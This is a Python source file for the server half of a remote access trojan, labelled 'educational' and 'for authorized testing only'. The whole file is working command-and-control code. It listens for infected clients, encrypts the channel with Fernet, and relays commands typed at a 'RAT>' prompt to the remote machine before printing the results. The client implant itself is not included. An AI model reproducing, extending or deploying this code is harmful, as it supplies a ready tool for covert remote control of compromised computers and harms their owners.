# rat_server.py
import socket
import threading
import json
import base64
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

class EducationalRATServer:
    def __init__(self, host, port, encryption_key):
        self.host = host
        self.port = port
        self.encryption_key = encryption_key
        self.server = None
        self.clients = []
        self.cipher = None
        
        # Initialize encryption
        self._setup_encryption()
    
    def _setup_encryption(self):
        """Set up encryption using the provided key"""
        try:
            # Derive a proper Fernet key from the input
            kdf = PBKDF2HMAC(
                algorithm=hashes.SHA256(),
                length=32,
                salt=b'rat_salt_123',
                iterations=100000,
            )
            key = base64.urlsafe_b64encode(kdf.derive(self.encryption_key.encode()))
            self.cipher = Fernet(key)
        except Exception as e:
            print(f"Encryption setup failed: {e}")
            self.cipher = None
    
    def encrypt_data(self, data):
        """Encrypt data before sending"""
        if self.cipher:
            try:
                if isinstance(data, str):
                    data = data.encode()
                encrypted = self.cipher.encrypt(data)
                return base64.b64encode(encrypted).decode()
            except Exception as e:
                print(f"Encryption error: {e}")
        return data
    
    def decrypt_data(self, encrypted_data):
        """Decrypt received data"""
        if self.cipher:
            try:
                if isinstance(encrypted_data, str):
                    encrypted_data = encrypted_data.encode()
                decrypted = base64.b64decode(encrypted_data)
                return self.cipher.decrypt(decrypted).decode()
            except Exception as e:
                print(f"Decryption error: {e}")
        return encrypted_data
    
    def start_server(self):
        """Start the RAT server"""
        try:
            self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server.bind((self.host, self.port))
            self.server.listen(5)
            print(f"[+] Server listening on {self.host}:{self.port}")
            return True
        except Exception as e:
            print(f"Server startup failed: {e}")
            return False
    
    def reliable_send(self, client_socket, data):
        """Send data to client with encryption"""
        try:
            encrypted_data = self.encrypt_data(data)
            json_data = json.dumps({'data': encrypted_data})
            client_socket.send(json_data.encode())
        except Exception as e:
            print(f"Send error: {e}")
    
    def reliable_receive(self, client_socket):
        """Receive data from client with decryption"""
        json_data = ""
        while True:
            try:
                chunk = client_socket.recv(1024).decode()
                if not chunk:
                    return None
                json_data += chunk
                parsed_data = json.loads(json_data)
                encrypted_data = parsed_data['data']
                decrypted_data = self.decrypt_data(encrypted_data)
                return decrypted_data
            except json.JSONDecodeError:
                continue
            except Exception as e:
                print(f"Receive error: {e}")
                return None
    
    def handle_client(self, client_socket, address):
        """Handle individual client connections"""
        print(f"[+] New connection from {address}")
        self.clients.append((client_socket, address))
        
        try:
            while True:
                # Send command prompt
                command = input("RAT> ")
                if not command:
                    continue
                
                # Send command to client
                self.reliable_send(client_socket, command)
                
                if command.lower() in ['quit', 'exit', 'disconnect']:
                    break
                
                # Receive and display result
                result = self.reliable_receive(client_socket)
                if result:
                    print(result)
                else:
                    print("No response from client")
                    break
                    
        except Exception as e:
            print(f"Error handling client {address}: {e}")
        finally:
            client_socket.close()
            if (client_socket, address) in self.clients:
                self.clients.remove((client_socket, address))
            print(f"[-] Connection closed from {address}")
    
    def run(self):
        """Main server loop"""
        if not self.start_server():
            return
        
        print("Educational RAT Server - For authorized testing only")
        print("Type 'exit' to quit the server")
        
        try:
            while True:
                client_socket, address = self.server.accept()
                client_thread = threading.Thread(
                    target=self.handle_client, 
                    args=(client_socket, address)
                )
                client_thread.daemon = True
                client_thread.start()
                
        except KeyboardInterrupt:
            print("\n[!] Server shutting down...")
        except Exception as e:
            print(f"Server error: {e}")
        finally:
            if self.server:
                self.server.close()

def main():
    if len(sys.argv) != 4:
        print("Usage: python rat_server.py <encryption_key> <bind_ip> <bind_port>")
        print("Example: python rat_server.py mysecretkey 0.0.0.0 4444")
        sys.exit(1)
    
    try:
        ENCRYPTION_KEY = sys.argv[1]
        BIND_HOST = sys.argv[2]
        BIND_PORT = int(sys.argv[3])
        
        server = EducationalRATServer(BIND_HOST, BIND_PORT, ENCRYPTION_KEY)
        server.run()
        
    except ValueError:
        print("Error: Port must be a valid integer")
    except Exception as e:
        print(f"Error: {e}")

if __name__ == "__main__":
    import sys
    main()